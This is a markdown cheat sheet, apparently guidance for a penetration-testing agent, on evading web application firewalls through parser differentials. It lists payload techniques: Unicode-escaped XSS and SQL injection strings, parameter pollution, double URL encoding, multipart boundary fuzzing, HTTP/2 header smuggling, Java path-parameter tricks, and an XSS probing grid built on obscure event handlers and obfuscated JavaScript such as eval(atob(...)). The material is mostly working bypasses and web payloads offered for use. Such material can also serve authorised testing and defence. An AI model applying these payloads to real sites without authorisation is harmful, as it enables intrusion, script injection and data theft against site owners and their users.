# WAF Evasion & Parser Differentials

## 1. Boundary & Normalization Mismatches (WAF vs Backend)

| Layer | Technique | Why Backends Still Parse It |
|---|---|---|
| Body inspection size limit | Prepend 64 KB / 128 KB / 1 MB benign JSON keys or form params | Cloud/CDN WAFs inspect first 8 KB–128 KB, forward full body to origin |
| JSON Unicode escaping | `"\u003cscript\u003e"`, `"\u0027 OR 1=1--"` | JSON parser unescapes before reaching SQL/HTML sink; raw regex WAF misses |
| Duplicate keys / HPP | `?id=1&id=UNION+SELECT` (ASP.NET joins `,`; PHP keeps last; Flask keeps first; Express turns array) | WAF checks first/single string; backend reads second/array |
| Content-Type swap | Switch `application/x-www-form-urlencoded` <-> `multipart/form-data` <-> `application/json` <-> `text/plain` | WAF inspects only form bodies; backend JSON/multipart parser accepts |
| Overlong / non-standard encoding | `%2527` (double URL decode), `%u0027` (IIS/legacy), `;jsessionid=...` path params | Servlet container (`;/..;/`) or reverse proxy strips differently than WAF |
| Multipart boundary fuzzing | Quoted boundary, extra whitespace, missing CRLF, UTF-8/RFC2231 filename* | ModSecurity/Envoy/origin disagree on parameter extraction |
| HTTP/2 header smuggling | `:path` pseudo-header injection, lowercase/uppercase mixed headers, TE/CL over H1.1 origin | Origin honors inner frame or differing Content-Length |

## 2. Protocol & Transport Pivots

1. **Test HTTP/1.1 vs HTTP/2**: WAF rules or gateway proxies sometimes normalize headers/paths differently across H2 streams vs H1.1 keep-alive connections (`curl --http1.1` vs `curl --http2` vs `web_burp_send_repeater`).
2. **Switch HTTP Method & Override Headers**: Try `POST` with query parameters moving to body (gateway query-string WAF bypassed when origin JSP/Servlet reads `request.getParameter()` from POST form body!), `X-HTTP-Method-Override`, `_method=PUT`.
3. **Path Parameter Matrix (Java / Spring / Liferay / Tomcat / Jetty)**:
   - `/o/foo;v=1/bar.jsp?param=...`
   - `/o/foo/..;/bar.jsp`
   - Case/trailing slash variations or `/o/foo.jsp/%20`

## 3. Systematic Oracle Probing Script Pattern

When automated WAF blocking happens, run a minimal binary probe grid before giving up:
1. Plain text canary -> `200`
2. Quote + angle bracket `"><x>` -> checks HTML tag escape
3. Style/CSS or benign attribute `" style="color:red" data-x="1` -> checks attribute breakout without event keywords
4. Non-standard interactive events: `<details open ontoggle=...>` / `<svg><animate onbegin=...>` / `<input autofocus onfocus=...>` / `<video><source onerror=...>` / `<body onpageshow=...>` / `popover` `onbeforetoggle` / `oncontentvisibilityautostatechange`
5. JS expression obfuscation without `alert`: `confirm`, `prompt`, `top['al'+'ert']`, `Reflect.apply`, `location`, `eval(atob(...))`, `document.title='XSS'`
6. Method/Body move: send exact same parameter inside `POST application/x-www-form-urlencoded` or `multipart/form-data` if query string WAF blocks GET.
